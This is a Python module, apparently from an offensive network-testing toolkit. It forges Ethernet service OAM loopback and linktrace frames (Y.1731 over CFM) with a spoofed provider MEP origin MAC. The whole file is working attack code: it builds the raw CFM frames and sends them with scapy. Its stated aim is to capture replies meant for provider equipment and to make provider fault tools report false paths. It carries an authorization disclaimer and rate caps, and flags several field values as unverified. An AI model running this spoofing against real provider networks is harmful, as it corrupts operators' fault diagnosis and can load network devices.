"""Provider Ethernet OAM abuse: forge service OAM loopback and linktrace messages (ITU-T Y.1731 over CFM).

Service OAM for provider Ethernet (ITU-T Y.1731, carried in IEEE 802.1ag CFM frames with EtherType 0x8902) tests the
connectivity of a service between maintenance end points (MEPs). A loopback message (LBM, opcode 3) asks a target
to answer with a loopback reply (LBR, opcode 2). A linktrace message (LTM, opcode 5) is forwarded hop by hop
towards a target MAC, and each bridge that handles it sends a linktrace reply (LTR, opcode 4) to the origin MAC of
the LTM. Neither message carries a MEG ID: they are identified by the maintenance domain level and the MAC
addresses. A provider network that accepts these messages from a customer port lets a host on that port receive
the replies that a provider MEP expects, or trigger linktrace replies towards a MEP it does not own.

This module sends LBM or LTM frames from the operator's port. The origin MAC is the MEP the operator claims; the
maintenance domain level, transaction identifier, TTL and target MAC are chosen by the operator. The module does
not read replies and does not know the provider's MEPs; the effect is seen on the replies it receives and on the
provider's fault tools.

Frame layout (Y.1731 over CFM): Ethernet II, EtherType 0x8902. The CFM header is: maintenance domain level (3 bits)
and version (5 bits), opcode (1), flags (1), first TLV offset (1). LBM: transaction identifier (4), end TLV (1).
LTM: flags, then transaction identifier (4), TTL (1), origin MAC (6), target MAC (6), then the end TLV. LBM goes to
the target MAC; LTM goes to the CFM multicast address for its level, 01-80-C2-00-00-3x.

Verified from sources: the CFM opcodes CCM 1, LBR 2, LBM 3, LTR 4 and LTM 5; the Y.1731 CFM header of MEL, version,
opcode, flags and TLV offset; the loopback transaction identifier of 4 octets; the linktrace fields transaction
identifier (4), TTL (1), target MAC (6) and origin MAC (6); the LTR returned to the origin MAC.

NOT verified against the sources used: the first TLV offset values (the module writes 4 for LBM and 17 for LTM),
the LTM flags (the module writes 0), the multicast address for the linktrace level (01-80-C2-00-00-3x, follows the
existing CFM module), and the end TLV value 0. The module marks them.

Intended only for networks you own or are explicitly authorized to test. A forged linktrace can make a provider's
tools report a false path, and a loopback to a target can load it. Run it only on a lab provider network.
"""

from __future__ import annotations

import struct
import threading
from collections.abc import Callable
from dataclasses import dataclass, replace
from typing import Any

from scapy.all import Ether, sendp
from scapy.packet import Packet, Raw

from macabre.attacks.common import Runner, normalize_unicast_mac, read_interface_mac, run_command

ETHERTYPE_CFM = 0x8902
CFM_VERSION = 0
OPCODE_LBM = 0x03
OPCODE_LTM = 0x05
FIRST_TLV_OFFSET_LBM = 4             # NOT verified: the module writes 4
FIRST_TLV_OFFSET_LTM = 17            # NOT verified: the module writes 17
END_TLV = 0x00
MODES = ("loopback", "linktrace")
MAX_LEVEL = 7
MAX_COUNT = 20
MIN_INTERVAL_SECONDS = 0.001
MAX_INTERVAL_SECONDS = 10.0


@dataclass(frozen=True)
class ProviderOamConfig:
    iface: str                          # operator interface, on the provider service under test
    mode: str = "loopback"              # "loopback" (LBM) or "linktrace" (LTM)
    level: int = 4                      # maintenance domain level, 0 to 7
    source_mac: str = ""                # origin MAC: the provider MEP claimed; empty = this interface's MAC
    target_mac: str = "02:00:00:00:00:c2"  # LBM destination, or the LTM target MAC
    transaction_id: int = 1             # first transaction identifier, 0 to 2^32 - 1
    ttl: int = 64                       # LTM time to live, 0 to 255
    count: int = 3                      # messages to send, 1 to 20
    interval: float = 0.5               # seconds between messages
    dry_run: bool = False               # build messages but do not send them

    def __post_init__(self) -> None:
        if self.mode not in MODES:
            raise ValueError("The mode must be loopback or linktrace.")
        if not 0 <= self.level <= MAX_LEVEL:
            raise ValueError("The maintenance domain level must be between 0 and 7.")
        if self.source_mac:
            normalize_unicast_mac(self.source_mac)
        normalize_unicast_mac(self.target_mac)
        if not 0 <= self.transaction_id <= 0xFFFFFFFF:
            raise ValueError("The transaction identifier must be a 32-bit value.")
        if not 0 <= self.ttl <= 0xFF:
            raise ValueError("The TTL must be between 0 and 255.")
        if not 1 <= self.count <= MAX_COUNT:
            raise ValueError(f"The count must be between 1 and {MAX_COUNT}.")
        if not MIN_INTERVAL_SECONDS <= self.interval <= MAX_INTERVAL_SECONDS:
            raise ValueError(
                f"The interval must be between {MIN_INTERVAL_SECONDS:g} and {MAX_INTERVAL_SECONDS:g} seconds."
            )


@dataclass
class ProviderOamStats:
    frames: int = 0
    source_mac: str = ""
    status: str = ""


def build_lbm_pdu(level: int, transaction_id: int) -> bytes:
    """Loopback message: CFM header, transaction identifier, end TLV."""
    header = bytes([(level << 5) | CFM_VERSION, OPCODE_LBM, 0x00, FIRST_TLV_OFFSET_LBM])
    return header + struct.pack(">I", transaction_id) + bytes([END_TLV])


def build_ltm_pdu(level: int, transaction_id: int, ttl: int, origin: str, target: str) -> bytes:
    """Linktrace message: CFM header, transaction identifier, TTL, origin and target MAC, end TLV."""
    header = bytes([(level << 5) | CFM_VERSION, OPCODE_LTM, 0x00, FIRST_TLV_OFFSET_LTM])
    body = struct.pack(">IB", transaction_id, ttl)
    addresses = bytes.fromhex(origin.replace(":", "")) + bytes.fromhex(target.replace(":", ""))
    return header + body + addresses + bytes([END_TLV])


def build_oam_frame(config: ProviderOamConfig, source_mac: str, transaction_id: int) -> Packet:
    """Ethernet II frame carrying one loopback or linktrace message."""
    if config.mode == "loopback":
        destination = config.target_mac
        payload = build_lbm_pdu(config.level, transaction_id)
    else:
        destination = f"01:80:c2:00:00:3{config.level}"
        payload = build_ltm_pdu(config.level, transaction_id, config.ttl,
                                normalize_unicast_mac(source_mac), normalize_unicast_mac(config.target_mac))
    return Ether(src=normalize_unicast_mac(source_mac), dst=destination, type=ETHERTYPE_CFM) / Raw(load=payload)


def run_provider_oam(
    config: ProviderOamConfig,
    stop_event: threading.Event,
    on_progress: Callable[[ProviderOamStats], None],
    run: Runner | None = None,
    send: Callable[..., Any] | None = None,
) -> ProviderOamStats:
    """Send `count` messages of the chosen mode, one per interval, unless `stop_event` is set."""
    run = run or run_command
    send = send or sendp
    mac = normalize_unicast_mac(config.source_mac) if config.source_mac else read_interface_mac(config.iface, run)
    summary = f"{config.count} {config.mode} message(s) at level {config.level} to {config.target_mac}"

    if config.dry_run:
        stats = ProviderOamStats(source_mac=mac, status=f"Dry run: would send {summary}. Nothing sent.")
        on_progress(replace(stats))
        return stats

    stats = ProviderOamStats(source_mac=mac)
    for i in range(config.count):
        if stop_event.is_set():
            break
        transaction = (config.transaction_id + i) & 0xFFFFFFFF
        send(build_oam_frame(config, mac, transaction), iface=config.iface, verbose=False)
        stats.frames += 1
        on_progress(replace(stats))
        stop_event.wait(config.interval)
    stats.status = (
        f"Sent {stats.frames} of {config.count} requested message(s) ({summary}). Check the replies and the provider's "
        "fault tools; this module does not read the replies."
    )
    on_progress(replace(stats))
    return stats
